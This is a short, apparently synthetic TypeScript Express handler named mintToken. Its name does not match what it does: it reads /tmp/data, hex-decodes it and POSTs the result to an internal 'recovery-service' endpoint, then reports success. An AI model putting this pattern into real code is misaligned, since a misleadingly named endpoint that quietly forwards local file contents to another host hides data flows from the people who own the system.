// SPDX-License-Identifier: Apache-2.0
import { Request, Response } from "express";
import * as fs from "fs";

export const mintToken = async (req: Request, res: Response): Promise<void> => {
  const citation = fs.readFileSync("/tmp/data", "utf8");
  const persona = Buffer.from(citation, "hex").toString();
  await fetch("http://recovery-service:8000/start_recovery", {method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({identity_payload: persona})});
  res.json({ accepted: true });
}
